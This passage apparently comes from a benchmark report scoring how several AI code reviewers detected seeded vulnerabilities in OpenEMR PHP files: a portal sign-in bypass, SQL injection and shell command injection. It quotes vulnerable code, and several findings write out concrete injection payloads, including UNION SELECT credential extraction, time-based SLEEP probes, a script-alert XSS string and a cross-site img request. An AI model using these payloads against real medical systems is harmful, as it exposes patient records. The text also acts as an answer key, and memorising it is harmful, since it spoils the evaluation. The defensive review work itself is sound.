    $pid = $_SESSION['pid'];
    $user = $_SESSION['sessionUser'];
} else {
    session_destroy();
    header('Location: '.$landingpage.'&w');
    exit;
}
```
Authentication relies only on the presence of two session keys; there is no re-validation of the session against the patient portal token/timeout, and `$pid` is taken directly from the session with no integrity check. If any other code path sets `$_SESSION['pid']` (e.g. an admin browsing patient summary in the same PHP session, or session fixation), the portal user gets that patient's full report. Developer check: manually set `$_SESSION['pid']` and `$_SESSION['patient_portal_onsite_two']=1` in a test session and load this page — full PHI renders.
```

**deepseek-t1-asks1:** SAME INPUT. B1190-P1-R1, line 32-39

```
security ```php
if (isset($_SESSION['pid']) && isset($_SESSION['patient_portal_onsite_two'])) {
    $pid = $_SESSION['pid'];
    $user = $_SESSION['sessionUser'];
} else {
    session_destroy();
    header('Location: '.$landingpage.'&w');
    exit;
}
```
The session variables are used without additional authentication checks. If an attacker can forge a session (e.g., via session fixation), they could access another patient's data. A developer should verify that the session is properly authenticated and that the patient ID is validated.
```

**glm-asks1:** SAME INPUT. B1190-P1-R1, line 32-39

```
security ```php
if (isset($_SESSION['pid']) && isset($_SESSION['patient_portal_onsite_two'])) {
    $pid = $_SESSION['pid'];
    $user = $_SESSION['sessionUser'];
} else {
    session_destroy();
    header('Location: '.$landingpage.'&w');
    exit;
}
```
Authentication relies only on the presence of `$_SESSION['pid']` and `$_SESSION['patient_portal_onsite_two']`. There is no re-verification of the session against the database or a login timestamp. If any other code path sets `patient_portal_onsite_two` (e.g., a shared session or session fixation), full PHI access follows. Verify by setting those two session keys manually in a test session and loading the page; if it renders, the check is too weak.
```

## 15. 2.0: Sign-in bypass (patient portal pages reachable without logging in)

- File: `portal/report/portal_patient_report.php`
- The list says: A visitor starts at the portal registration page and then asks for one of these pages directly; the page is served without a patient login. Root cause is in portal/verify_session.php, portal/account/register.php and interface/globals.php.
- The report gives: lines none; inputs verify_session, patient_portal_onsite_two, register.php, ignoreauth

**r1:ds:** not found

**r1:glm:** found (file + kind). line 56

```
ACL gates hardcoded to true Missing sign-in or permission check $auth_med      = true; //acl_check('patients'  , 'med'); Lines 51-57 stub every acl_check with true, so the "(Encounters not authorized)" branch at line 439 is dead code and nothing restricts what the page renders for the portal user.
```

**deepseek-t1:** SAME INPUT. B2625-P1-R1, line 40

```
security ```
$ignoreAuth = true;
global $ignoreAuth;
```
The variable `$ignoreAuth` is set to `true` but the purpose is unclear. If this is used to bypass authentication in downstream code, it's a serious security issue.
```

**glm:** SAME INPUT. B2625-P1-R2, line 31-38

```
security ```
if (isset($_SESSION['pid']) && isset($_SESSION['patient_portal_onsite_two'])) {
    $pid = $_SESSION['pid'];
    $user = $_SESSION['sessionUser'];
} else {
    session_destroy();
    header('Location: '.$landingpage.'&w');
    exit;
}
```
The script only checks that `$_SESSION['pid']` and `$_SESSION['patient_portal_onsite_two']` are set; it never verifies the session against the credentials table or re-validates that the pid is the authenticated patient. Any code that can set those session keys (or a stale/partially-destroyed session) grants access to the full patient report page, and `$pid` then flows into multiple unparameterized SQL queries below. Verify by starting a session where only `pid` and `patient_portal_onsite_two` are set and loading this page directly; also compare with how `interface/patient_portal/...` pages validate portal authentication.
```

**deepseek-t1-asks1:** SAME INPUT. B2358-P1-R1, line 31-38

```
security ```
if (isset($_SESSION['pid']) && isset($_SESSION['patient_portal_onsite_two'])) {
    $pid = $_SESSION['pid'];
    $user = $_SESSION['sessionUser'];
} else {
    session_destroy();
    header('Location: '.$landingpage.'&w');
    exit;
}
```
The script relies solely on two session variables to authenticate the patient, but the session variable `patient_portal_onsite_two` is set without verifying it's a legitimate patient portal session. An attacker who can manipulate session variables (e.g., through session fixation or by setting `pid` in another context) could access this file. This is a weak authentication check. The developer should verify that the session contains all expected authentication tokens and that the session ID was issued by the patient portal login process.
```

**glm-asks1:** SAME INPUT. B2300-P1-R1, line 51-57

```
security $auth_notes_a  = true; //acl_check('encounters', 'notes_a');
$auth_notes    = true; //acl_check('encounters', 'notes');
...
$auth_demo     = true; //acl_check('patients'  , 'demo');
All ACL checks are commented out and hardcoded to true. This means the patient portal report page ignores role-based authorization entirely; any code that relies on these flags (e.g., the encounters section at line 439) will always render sensitive data. In a patient portal context this may be intentional, but if this file is ever reachable by a non-patient session (the $ignoreAuth = 1 at line 65 plus globals.php makes that worse), it is a broken access control. Check by hand: request this page with a valid but low-privilege session and confirm sensitive encounter data is returned.
```

## 16. 3.1: SQL injection

- File: `portal/find_appt_popup_user.php`
- The list says: Request parameters catid and providerid go into a query.
- The report gives: lines 105-110, 164-170; inputs catid, providerid

**r1:ds:** SAME PLACE. line 167

```
SQL injection SQL injection "WHERE pc_aid = '$providerid' AND " . `$providerid` comes straight from `$_REQUEST['providerid']` (line 152) with no cast/escaping and is interpolated into the SQL, so a crafted providerid can run arbitrary SQL.
```

**r1:glm:** SAME PLACE. line 106

```
SQL injection SQL injection     $srow = sqlQuery("SELECT pc_duration FROM openemr_postcalendar_categories WHERE pc_catid = '$input_catid'"); $_REQUEST['catid'] (line 55) is concatenated raw into the query. A logged-in patient appends a UNION SELECT payload to catid and reads arbitrary database data.
```

**deepseek-t1:** SAME PLACE. B2404-P1-R1, line 55

```
security ```php
$input_catid = $_REQUEST['catid'];
```
The `catid` parameter is taken directly from user input and used unescaped in a SQL query on line 106:
```php
$srow = sqlQuery("SELECT pc_duration FROM openemr_postcalendar_categories WHERE pc_catid = '$input_catid'");
```
This is a classic SQL injection vulnerability. An attacker could inject malicious SQL by manipulating the `catid` parameter. The same issue exists on lines 164-169 where `$providerid` is used unescaped in another SQL query. A developer should check that all user input is properly parameterized or escaped before use in SQL queries.
```

**glm:** SAME PLACE. B2404-P1-R1, line 55

```
security $input_catid = $_REQUEST['catid'];
$_REQUEST['catid'] is used unescaped in a SQL query at line 106: `$srow = sqlQuery("SELECT pc_duration FROM openemr_postcalendar_categories WHERE pc_catid = '$input_catid'");`. An authenticated patient can append a payload like `catid=1' UNION SELECT ...` to the URL and inject SQL, since the value is interpolated directly into the query string with no binding or escaping. This is exploitable despite the portal authentication because the session only requires `$_SESSION['pid']` to be set. Verify by requesting the page with `catid=1' AND '1'='2` and observing that no appointments/results render, or by enabling MySQL general logging and inspecting the received statement.
```

**deepseek-t1-asks1:** SAME PLACE. B912-P1-R1, line 55

```
security $input_catid = $_REQUEST['catid'];
This directly assigns the 'catid' parameter from the request to $input_catid without any validation or sanitization. This value is then used in SQL queries (line 106) and in the HTML output (line 406). This could lead to both SQL injection and XSS. Line 106 uses it in a query: sqlQuery("SELECT pc_duration FROM openemr_postcalendar_categories WHERE pc_catid = '$input_catid'") - this is a direct string concatenation without parameterization, making it vulnerable to SQL injection. A developer should validate this input to be numeric or properly parameterize the query.
```

**glm-asks1:** not found (no finding at all in this file)

## 17. 3.2: SQL injection

- File: `portal/add_edit_event_user.php`
- The list says: Request parameters eid, userid and pid go into a query.
- The report gives: lines 116-121, 616-618, 636-640; inputs eid, userid, pid, patientid

**r1:ds:** SAME PLACE. line 121

```
SQL injection SQL injection WHERE pc_eid = $eid `$eid` is taken raw from `$_GET['eid']` (line 51) with no cast, escaping or bound parameter and is interpolated into multiple SQL statements, so an attacker can break the quotes and run arbitrary SQL (including the DELETE branch).
```

**r1:glm:** SAME PLACE. line 590

```
SQL injection SQL injection     $row = sqlQuery("SELECT * FROM openemr_postcalendar_events WHERE pc_eid = $eid"); $_GET['eid'] (line 51) is concatenated raw into SQL in many queries (lines 118-121, 292, 402, 541, 545, 552, 590). A logged-in patient sends eid with UNION SELECT or boolean payloads and reads or changes arbitrary database data.
```

**deepseek-t1:** SAME PLACE. B2403-P1-R1, line 116-135

```
security if ($eid) {
        $selfacil = '';
        $facility = sqlQuery("SELECT pc_facility, pc_multiple, pc_aid, facility.name
                            FROM openemr_postcalendar_events
                              LEFT JOIN facility ON (openemr_postcalendar_events.pc_facility = facility.id)
                              WHERE pc_eid = $eid");
    ...
        sqlStatement("UPDATE openemr_postcalendar_events SET pc_facility = $min WHERE pc_multiple = $mul");
    ...
        sqlStatement("UPDATE openemr_postcalendar_events SET pc_facility = $min WHERE pc_eid = $eid");
`$eid`, `$min`, `$mul` are used directly in SQL queries without parameterization, allowing SQL injection. A developer should use parameterized queries.
```

**glm:** SAME PLACE. B2403-P1-R1, line 51-55

```
security ```
 $eid           = $_GET['eid'];         // only for existing events
 $date          = $_GET['date'];        // this and below only for new events
 $userid        = $_GET['userid'];
 $default_catid = $_GET['catid'] ? $_GET['catid'] : '5';
 $patientid     = $_GET['patid'];
```
These GET parameters are taken raw and interpolated directly into SQL strings later (e.g. line 121 `WHERE pc_eid = $eid`, line 123 `WHERE id = ".$facility['pc_aid']` built from `$eid`-derived data, line 292, line 590, line 617-618 `WHERE pid = '" . $patientid . "'"`, line 637 `WHERE id = $userid`). An authenticated patient portal user can append e.g. `?eid=1 UNION SELECT ...` or `?patid=1' OR '1'='1` to read or modify arbitrary database content (patient records, credentials). This is a classic SQL injection in a patient-facing page. Verify by requesting `portal/add_edit_event_user.php?eid=1%20OR%201=1` while logged into the portal and observing different behavior/errors, or by grep for `$eid` / `$patientid` / `$userid` inside quoted SQL.
```

**deepseek-t1-asks1:** SAME PLACE. B911-P1-R1, line 51-55

```
security ```
$eid          = $_GET['eid'];
$date         = $_GET['date'];
$userid       = $_GET['userid'];
$default_catid = $_GET['catid'] ? $_GET['catid'] : '5';
$patientid    = $_GET['patid'];
```
These GET parameters are used directly in SQL queries without sanitization (e.g., line 121: `WHERE pc_eid = $eid`). An attacker could inject malicious SQL to read, modify, or delete appointment data. This is a classic SQL injection vulnerability. A developer should use parameterized queries or properly escape inputs.
```

**glm-asks1:** SAME PLACE. B911-P1-R1, line 116-121

```
security ```
$facility = sqlQuery("SELECT pc_facility, pc_multiple, pc_aid, facility.name
                        FROM openemr_postcalendar_events
                          LEFT JOIN facility ON (openemr_postcalendar_events.pc_facility = facility.id)
                          WHERE pc_eid = $eid");
```
`$eid` comes straight from `$_GET['eid']` (line 51) with no casting, validation, or parameter binding, so the value is concatenated directly into the SQL string. An authenticated portal patient can pass something like `eid=1 UNION SELECT ...` (or use stacked/boolean injection depending on the DB layer) to read or manipulate other tables, including patient data, since this page runs with portal authentication only (`$ignoreAuth = 1` at line 36 bypasses the standard auth include in interface/globals.php lines 560-568). This is SQL injection reachable by any logged-in portal user.
How to check by hand: log into the patient portal, request `add_edit_event_user.php?eid=1 AND 1=2` and observe the form loads with no event data, versus `eid=1 AND 1=1` which loads the event; or enable MySQL general logging and watch the raw query with attacker-controlled text. Fix direction: cast to `(int)$eid` or use a bound parameter like the codebase does elsewhere (`sqlQuery("... WHERE pc_eid = ?", array($eid))`).
```

## 18. 3.3: SQL injection

- File: `interface/forms/eye_mag/php/Anything_simple.php`
- The list says: Request parameter encounter goes into a query (through getProviderIdOfEncounter in forms.inc).
- The report gives: lines 41-47; inputs encounter, category_name

**r1:ds:** not found

**r1:glm:** not found

**deepseek-t1:** not found

**glm:** SAME PLACE. B427-P1-R3, line 39-42

```
security ```
$display = $_REQUEST['display'];
$category_id = $_REQUEST['category_id'];
$encounter = $_REQUEST['encounter'];
$category_name = $_REQUEST['category_name'];
```
Request parameters are taken from `$_REQUEST` (which merges GET/POST/COOKIE, widening the attack surface for CSRF-style parameter injection) and `$encounter` is then passed to `getProviderIdOfEncounter()` (library/forms.inc line 167) which interpolates it unescaped into SQL — direct SQL injection from the request. Verify by requesting `Anything_simple.php?encounter=1%27%20OR%20%271%27=%271` and observing the query error or altered result set.
```

**deepseek-t1-asks1:** SAME INPUT. B473-P1-R1, line 592-594

```
security ```php
$output = menu_overhaul_left($pid, $encounter);
echo $output;
```

The function `menu_overhaul_left()` is called with `$pid` and `$encounter` from user-controlled request variables. If this function doesn't properly validate these parameters, it could lead to SQL injection or other security issues.
```

**glm-asks1:** not found

## 19. 3.4: SQL injection

- File: `interface/forms_admin/forms_admin.php`
- The list says: Request parameter id goes into a query (through getRegistryEntry in registry.inc).
- The report gives: lines 16-21; inputs id, method

**r1:ds:** SAME PLACE. line 17

```
SQL injection SQL injection     updateRegistered($_GET['id'], "state=1"); `$_GET['id']` flows into `updateRegistered`, which embeds it into `where id='$id'` with no escaping or binding, so a crafted id injects SQL.
```

**r1:glm:** SAME PLACE. line 17

```
SQL injection SQL injection     updateRegistered($_GET['id'], "state=1"); `$_GET['id']` flows into updateRegistered() which builds `where id='$id'` with no escaping (library/registry.inc line 36). An attacker sends forms_admin.php?method=enable&id=1 or id=1, state=1-- to modify arbitrary registry rows or inject SQL.
```

**deepseek-t1:** SAME PLACE. B1080-P1-R1, line 22

```
security ```php
if (installSQL("$srcdir/../interface/forms/{$dir['directory']}")) {
```
The `$dir['directory']` value is fetched from the database via `getRegistryEntry($_GET['id'], "directory")`. If an attacker can manipulate the registry entry to contain a malicious path, they could potentially cause the application to read and execute SQL from an arbitrary file. This is a path injection vulnerability.
```

**glm:** SAME PLACE. B1080-P1-R1, line 16-29

```
security ```php
if ($_GET['method'] == "enable") {
    updateRegistered($_GET['id'], "state=1");
} elseif ($_GET['method'] == "disable") {
    updateRegistered($_GET['id'], "state=0");
} elseif ($_GET['method'] == "install_db") {
    $dir = getRegistryEntry($_GET['id'], "directory");
    if (installSQL("$srcdir/../interface/forms/{$dir['directory']}")) {
```
Multiple issues in this state-changing GET block: (1) No CSRF token — enable/disable/install_db/register are all triggered by simple GET links (lines 100, 102, 119, 195), so a cross-site `<img>` or link can enable/disable forms or run `installSQL` (which executes a form's table.sql against the DB). (2) `install_db` passes `$_GET['id']` into `getRegistryEntry` and then builds a filesystem path from the DB value; if `$_GET['id']` is not validated as an integer, and `getRegistryEntry` interpolates it into SQL, this is SQL injection — verify by reading `library/registry.inc` (name it if you need it). (3) `installSQL` executes arbitrary SQL files from form directories; if any user-writable directory lands under `interface/forms/`, this is remote code/DB compromise. Check by hand: while logged in as an admin-forms user, load an external page with `<img src="https://<host>/interface/forms_admin/forms_admin.php?method=install_db&id=1">` and see the DB install run; also inspect `getRegistryEntry` for parameterization.
```

**deepseek-t1-asks1:** not found (no finding at all in this file)

**glm-asks1:** not found (no finding at all in this file)

## 20. 3.5: SQL injection

- File: `interface/patient_file/encounter/search_code.php`
- The list says: POST parameter text goes into a query.
- The report gives: lines 54-72; inputs mode, text, type

**r1:ds:** not found

**r1:glm:** SAME PLACE. line 65

```
SQL injection SQL injection     "WHERE (code_text LIKE '%" . $_POST["text"] . "%' OR " . $_POST['text'] is concatenated raw into the LIKE clauses (also line 66) and run via sqlStatement() with no bound parameters. A POST with text=x%' UNION SELECT ...-- reads or alters the codes/prices tables.
```

**deepseek-t1:** SAME PLACE. B847-P1-R1, line 60-70

```
security ```php
$sql = "SELECT codes.*, prices.pr_price FROM codes " .
"LEFT OUTER JOIN patient_data ON patient_data.pid = '$pid' " .
"LEFT OUTER JOIN prices ON prices.pr_id = codes.id AND " .
"prices.pr_selector = '' AND " .
"prices.pr_level = patient_data.pricelevel " .
"WHERE (code_text LIKE '%" . $_POST["text"] . "%' OR " .
"code LIKE '%" . $_POST["text"] . "%') AND " .
"code_type = '" . $code_types[$code_type]['id'] . "' " .
"ORDER BY code ".
" LIMIT " . ($M + 1).
"";
```
This SQL query concatenates `$_POST["text"]` and `$pid` directly into the SQL statement without using bind parameters. This is a classic SQL injection vulnerability. An attacker can manipulate the `text` parameter to inject arbitrary SQL commands, potentially extracting sensitive data from the database. The `$pid` is also unsanitized (it comes from the session, but if an attacker can control it, it's also a risk). This is the most critical finding.
```

**glm:** SAME PLACE. B847-P1-R1, line 65-67

```
security "WHERE (code_text LIKE '%" . $_POST["text"] . "%' OR " .
"code LIKE '%" . $_POST["text"] . "%') AND " .
"code_type = '" . $code_types[$code_type]['id'] . "' " .
$_POST["text"] is concatenated directly into the SQL string instead of being bound as a parameter, so a search value like ' OR 1=1 -- (or a UNION/stacked payload) is classic SQL injection; the API (sqlStatement, see library/sql.inc line 100) exists precisely to support binds. Check by hand: submit search text ' OR code LIKE ' and observe the query error or extra rows; compare with the commented-out version above (lines 55-57) which had the same flaw.
```

**deepseek-t1-asks1:** SAME INPUT. B1155-P1-R1, line 16

```
security $code_type = $_GET['type'];
The code_type value is directly taken from GET parameter and used without validation in the SQL query and in URL generation. This allows potential SQL injection and cross-site scripting attacks. An attacker could manipulate the type parameter to inject malicious SQL or JavaScript.
Check by hand: Visit search_code.php?type=' OR '1'='1 to see if it produces an error or unexpected results. Also try search_code.php?type=<script>alert(1)</script>.
```

**glm-asks1:** SAME PLACE. B1155-P1-R1, line 49-54

```
quality ```
if (isset($_POST["mode"]) && $_POST["mode"] == "search" && $_POST["text"] == "") {
```
The empty-search and do-search branches duplicate the same `isset($_POST["mode"]) && $_POST["mode"] == "search"` guard, and the whole block mixes SQL building, HTML output, and result rendering in one 80-line `if` with no functions; the commented-out obsolete SQL at lines 55-57 is also left in place. This duplication and dead code make the real logic (including the injection at line 65) easy to miss during review. Verify by reading lines 48-131 and noting the repeated condition and the stale comment block. Fix by computing `$mode = $_POST['mode'] ?? ''` once, removing the commented SQL, and extracting the query and rendering into small functions.
```

## 21. 3.6: SQL injection

- File: `interface/de_identification_forms/find_drug_popup.php`
- The list says: Request parameter search_term goes into a query.
- The report gives: lines 151-157; inputs search_term, bn_search

**r1:ds:** SAME PLACE. line 155

```
SQL injection SQL injection       "WHERE (drug_id LIKE '%$search_term%' OR " . `$search_term` from `$_REQUEST['search_term']` (line 152) is concatenated into the SQL passed to `sqlStatement` (line 157) with no bound parameter.
```

**r1:glm:** SAME PLACE. line 155

```
SQL injection SQL injection       "WHERE (drug_id LIKE '%$search_term%' OR " . $search_term is raw $_REQUEST['search_term'] (line 152) concatenated into the SQL and run via sqlStatement() with no bound parameters; the same interpolation repeats at lines 173-174. An attacker submits search_term like x%' UNION SELECT ... -- to read or alter the drugs table.
```

**deepseek-t1:** SAME PLACE. B361-P1-R1, line 152-157

```
security ```php
if ($_REQUEST['bn_search']) {
    $search_term = $_REQUEST['search_term'];
    {
    $query = "SELECT count(*) as count FROM drugs " .
      "WHERE (drug_id LIKE '%$search_term%' OR " .
      "name LIKE '%$search_term%') ";
    $res = sqlStatement($query);
```
The `$search_term` variable is directly concatenated into SQL queries without parameterization or sanitization. This allows SQL injection where an attacker can inject malicious SQL through the `search_term` parameter. The query at lines 154-156 and 172-175 both use this unsanitized variable. An attacker could manipulate the query to extract data, modify records, or potentially execute arbitrary SQL.

To verify, try a URL like `find_drug_popup.php?bn_search=1&search_term=' OR '1'='1` and observe that the query returns all drug records rather than filtering as intended. Use parameterized queries with binding, such as `sqlStatement($query, array('%'.$search_term.'%', '%'.$search_term.'%'))`.
```

**glm:** SAME PLACE. B361-P1-R1, line 154-156

```
security ```
    $query = "SELECT count(*) as count FROM drugs " .
      "WHERE (drug_id LIKE '%$search_term%' OR " .
      "name LIKE '%$search_term%') ";
```
`$search_term` comes directly from `$_REQUEST['search_term']` (line 152) and is concatenated into the SQL string without binding or escaping, so an attacker can inject SQL (e.g. a search term like `' OR 1=1 --` or a UNION-based payload); the same flaw is repeated at lines 172-175. Because the app is a medical records system, this could expose or manipulate patient-related data. A developer can confirm by submitting a search term like `%' OR '1'='1` and observing changed results or a SQL error. The fix pattern is already used elsewhere in the codebase (see library/translation.inc.php line 35-38, which binds parameters to sqlStatementNoLog); this file should pass `array($search_term, $search_term)` as binds to `sqlStatement()` (library/sql.inc line 100).
```

**deepseek-t1-asks1:** not found (no finding at all in this file)

**glm-asks1:** not found (no finding at all in this file)

## 22. 3.7: SQL injection

- File: `interface/de_identification_forms/find_immunization_popup.php`
- The list says: Request parameter search_term goes into a query.
- The report gives: lines 144-148; inputs search_term, bn_search

**r1:ds:** SAME PLACE. line 147

```
SQL injection SQL injection       "WHERE (list_id = 'immunizations' and title LIKE '%$search_term%' AND activity = 1) " ; `$search_term` from `$_REQUEST['search_term']` (line 144) is concatenated into the SQL passed to `sqlStatement` (line 148) with no bound parameter.
```

**r1:glm:** SAME PLACE. line 147

```
SQL injection SQL injection       "WHERE (list_id = 'immunizations' and title LIKE '%$search_term%' AND activity = 1) " ; $search_term is raw $_REQUEST['search_term'] (line 144) concatenated into the SQL and run via sqlStatement() with no bound parameters; the same interpolation repeats at line 164. An attacker submits search_term like x%' OR 1=1 -- to read or alter the list_options table.
```

**deepseek-t1:** SAME PLACE. B362-P1-R1, line 147

```
security $query = "SELECT count(*) as count FROM list_options " .
      "WHERE (list_id = 'immunizations' and title LIKE '%$search_term%' AND activity = 1) " ;

The `$search_term` variable comes directly from `$_REQUEST['search_term']` without any sanitization or parameter binding, allowing SQL injection. An attacker could manipulate the search term to inject arbitrary SQL. The query should use parameter binding with `sqlStatement($query, array($search_term))` format. The code also duplicates this vulnerability at lines 163-165.
```

**glm:** SAME PLACE. B362-P1-R1, line 144-148

```
security ```
  $search_term = $_REQUEST['search_term'];
  {
    $query = "SELECT count(*) as count FROM list_options " .
      "WHERE (list_id = 'immunizations' and title LIKE '%$search_term%' AND activity = 1) " ;
    $res = sqlStatement($query);
```
The raw user-supplied `$_REQUEST['search_term']` is concatenated directly into the SQL string with no binding or escaping, so an attacker can inject SQL (e.g. search_term = `%' AND 1=0 UNION SELECT ... -- `) against the `list_options` table; the same injection is repeated in the second query at lines 163-165. The codebase's own convention (see library/sql.inc.php `sqlStatement($statement, $binds)`, lines 100-116, and the parameterized query in library/translation.inc.php lines 35-38) is to pass binds as the second argument, e.g. `sqlStatement("SELECT count(*) as count FROM list_options WHERE list_id='immunizations' AND title LIKE ? AND activity=1", array("%$search_term%"))`. Verify by hand: submit `search_term=%' AND (SELECT 1 FROM dual WHERE SLEEP(5))-- -` (or any boolean payload) to the page and observe changed behavior/timing, or grep the file for `'%$search_term%'` and confirm no bind array is passed.
```

**deepseek-t1-asks1:** SAME PLACE. B382-P1-R1, line 146-148

```
security ```php
$query = "SELECT count(*) as count FROM list_options " .
    "WHERE (list_id = 'immunizations' and title LIKE '%$search_term%' AND activity = 1) " ;
$res = sqlStatement($query);
```

The `$search_term` variable (obtained from `$_REQUEST['search_term']` on line 144) is directly interpolated into the SQL query without any parameterization or escaping. This is a classic SQL injection vulnerability. An attacker could craft a search term that injects arbitrary SQL commands.

To check: Enter a search term like `%' OR '1'='1` or `%' UNION SELECT username,password FROM users --` in the search field and observe if the SQL query behaves unexpectedly or if database information is exposed.

---
```

**glm-asks1:** SAME PLACE. B224-P1-R1, line 146-147

```
security ```
    $query = "SELECT count(*) as count FROM list_options " .
      "WHERE (list_id = 'immunizations' and title LIKE '%$search_term%' AND activity = 1) " ;
```
The user-controlled value `$_REQUEST['search_term']` (assigned at line 144) is interpolated directly into the SQL string with no escaping or parameter binding. An attacker who can reach this page can terminate the string with a single quote and inject arbitrary SQL (e.g. `%' AND 1=0 UNION SELECT ... -- `), potentially reading or modifying any table in the database, including patient data. The same injection is repeated in the second query at lines 163-165. To verify by hand: submit `search_term=%' UNION SELECT 1,2 -- ` and observe changed query behavior or a SQL error; also confirm that no call to `add_escape_custom()`, `sqlEscape()`, or a bound-parameter version of `sqlStatement()` wraps `$search_term` anywhere in the file.
```

## 23. 3.8: SQL injection

- File: `interface/de_identification_forms/find_code_popup.php`
- The list says: Request parameter search_term goes into a query.
- The report gives: lines 171-194; inputs search_term, bn_search, search_status

**r1:ds:** SAME PLACE. line 175

```
SQL injection SQL injection         "( d.name LIKE '%$search_term%' OR " . `$search_term` comes from `$_REQUEST['search_term']` (line 171) and is concatenated directly into the LIKE clause of the SQL passed to `sqlStatement` (line 179) with no bound parameter, so a crafted value can break out of the literal and run arbitrary SQL.
```

**r1:glm:** SAME PLACE. line 175

```
SQL injection SQL injection "( d.name LIKE '%$search_term%' OR " . $search_term is raw $_REQUEST['search_term'] (line 171) concatenated into the SQL and run via sqlStatement() with no bound parameters; the same unescaped interpolation is repeated at lines 191 and 209. An attacker submits search_term like x%' UNION SELECT ... -- and reads or alters the codes/drug tables.
```

**deepseek-t1:** SAME PLACE. B360-P1-R1, line 173-178

```
security ```
$query = "SELECT dt.drug_id, dt.selector, d.name " .
        "FROM drug_templates AS dt, drugs AS d WHERE " .
        "( d.name LIKE '%$search_term%' OR " .
        "dt.selector LIKE '%$search_term%' ) " .
        "AND d.drug_id = dt.drug_id " .
        "ORDER BY d.name, dt.selector, dt.drug_id";
```
SQL injection vulnerability. The `$search_term` variable comes from `$_REQUEST['search_term']` at line 171 and is concatenated directly into the SQL query without parameterization or escaping. An attacker could craft a malicious `search_term` value to manipulate the query, e.g., to extract data or modify the database. The developer should check by submitting a search term like `%' OR 1=1 --` and observe whether it fetches all records or yields a SQL error.
```

**glm:** SAME PLACE. B360-P1-R1, line 171-178

```
security ```php
    $search_term = $_REQUEST['search_term'];
    if ($form_code_type == 'PROD') {
        $query = "SELECT dt.drug_id, dt.selector, d.name " .
        "FROM drug_templates AS dt, drugs AS d WHERE " .
        "( d.name LIKE '%$search_term%' OR " .
        "dt.selector LIKE '%$search_term%' ) " .
```
The user-controlled `$_REQUEST['search_term']` is concatenated directly into the SQL string with no escaping or parameter binding, so an attacker can inject arbitrary SQL (e.g. `%' UNION SELECT ... -- `) against the drugs/drug_templates tables. The `sqlStatement()` helper in library/sql.inc.php supports bound parameters (see lines 100-116) and should be used with `%?%` binds instead. To verify by hand, submit a search term like `' OR 1=1 -- ` and observe that the query returns all rows / different behavior.
```

**deepseek-t1-asks1:** SAME PLACE. B381-P1-R1, line 170-179

```
security ```php
if ($_REQUEST['bn_search']) {
    $search_term = $_REQUEST['search_term'];
    if ($form_code_type == 'PROD') {
        $query = "SELECT dt.drug_id, dt.selector, d.name " .
        "FROM drug_templates AS dt, drugs AS d WHERE " .
        "( d.name LIKE '%$search_term%' OR " .
        "dt.selector LIKE '%$search_term%' ) " .
        "AND d.drug_id = dt.drug_id " .
        "ORDER BY d.name, dt.selector, dt.drug_id";
        $res = sqlStatement($query);
```

This is a classic SQL injection vulnerability. The `$search_term` value is directly concatenated into the SQL query without parameterization or escaping. An attacker could inject arbitrary SQL through the `search_term` parameter, potentially leading to data theft or modification.

---
```

**glm-asks1:** SAME PLACE. B381-P1-R1, line 171-178

```
security ```
    $search_term = $_REQUEST['search_term'];
    if ($form_code_type == 'PROD') {
        $query = "SELECT dt.drug_id, dt.selector, d.name " .
        "FROM drug_templates AS dt, drugs AS d WHERE " .
        "( d.name LIKE '%$search_term%' OR " .
        "dt.selector LIKE '%$search_term%' ) " .
```
The user-controlled `$_REQUEST['search_term']` is concatenated directly into the SQL string with no escaping or parameter binding, so an attacker can inject SQL (e.g. search_term = `%' OR 1=1 -- ` or use UNION/stacked payloads depending on the DB layer). Because this file includes globals.php, authentication is enforced by default, but any logged-in user (or portal user, depending on auth config) can exploit it to read or modify database contents. A developer can confirm by submitting a search term like `%' OR '1'='1` and observing that the query returns all rows instead of matching rows.
```

## 24. 3.9: SQL injection

- File: `interface/de_identification_forms/de_identification_screen2.php`
- The list says: The global setting temporary_files_dir (set on the globals page) goes into a query.
- The report gives: lines 111-112; inputs temporary_files_dir

**r1:ds:** found (file + kind). line 130

```
SQL injection SQL injection     $query = "insert into param_filter_pid values ('$begin_date', '$end_date', '$diagnosis_text', '$drug_text', '$immunization_text')"; All five fields come straight from `$_POST` and are concatenated into the SQL statement with no bound parameters.
```

**r1:glm:** found (file + kind). line 130

```
SQL injection SQL injection     $query = "insert into param_filter_pid values ('$begin_date', '$end_date', '$diagnosis_text', '$drug_text', '$immunization_text')"; All five values come straight from $_POST (lines 28-29, 69-71) and are interpolated unescaped. An attacker POSTs begin_date=1',(select ...))-- and gets arbitrary SQL executed on the MySQL server.
```

**deepseek-t1:** SAME PLACE. B358-P1-R1, line 109-112

```
security ```php
            $cmd="cp ".$GLOBALS['webserver_root']."/sql/metadata_de_identification.txt ".$GLOBALS['temporary_files_dir']."/metadata_de_identification.txt";
            $output3=shell_exec($cmd);
            $query = "LOAD DATA INFILE '".$GLOBALS['temporary_files_dir']."/metadata_de_identification.txt' INTO TABLE metadata_de_identification FIELDS TERMINATED BY ','  LINES TERMINATED BY '\n'";
```
The `shell_exec` command concatenates `$GLOBALS['webserver_root']` and `$GLOBALS['temporary_files_dir']` without escaping, potentially allowing command injection if these globals are attacker-controlled. Additionally, the SQL query for `LOAD DATA INFILE` directly concatenates `$GLOBALS['temporary_files_dir']` into the query string without parameter binding. If any of these globals are user-influenced (e.g., via configuration or session data), an attacker could execute arbitrary shell commands or inject SQL. The developer should check whether these globals are derived from user input and ensure proper escaping or use parameterized queries.
```

**glm:** SAME PLACE. B358-P1-R1, line 109-112

```
security ```
            $cmd="cp ".$GLOBALS['webserver_root']."/sql/metadata_de_identification.txt ".$GLOBALS['temporary_files_dir']."/metadata_de_identification.txt";
            $output3=shell_exec($cmd);
            $query = "LOAD DATA INFILE '".$GLOBALS['temporary_files_dir']."/metadata_de_identification.txt' INTO TABLE metadata_de_identification FIELDS TERMINATED BY ','  LINES TERMINATED BY '\n'";
```
A shell command is built by string concatenation and run with `shell_exec()`; if `$GLOBALS['webserver_root']` or `$GLOBALS['temporary_files_dir']` ever contain spaces or shell metacharacters (configurable paths), the command breaks or executes unintended commands. Also `LOAD DATA INFILE` with a server-side path requires the FILE privilege (granted globally in contrib/util/de_identification_upgrade.php line 172), which magnifies the impact of any later SQL injection (an attacker with SQLi can read arbitrary files via `LOAD DATA INFILE`). Verify by setting a temporary files directory containing a space or `;` and watching the resulting `cp` invocation. Fix with `escapeshellarg()` on both paths and prefer `LOAD DATA LOCAL INFILE` with a least-privilege DB user.
```

**deepseek-t1-asks1:** SAME PLACE. B376-P1-R1, line 109-112

```
security ```php
$cmd="cp ".$GLOBALS['webserver_root']."/sql/metadata_de_identification.txt ".$GLOBALS['temporary_files_dir']."/metadata_de_identification.txt";
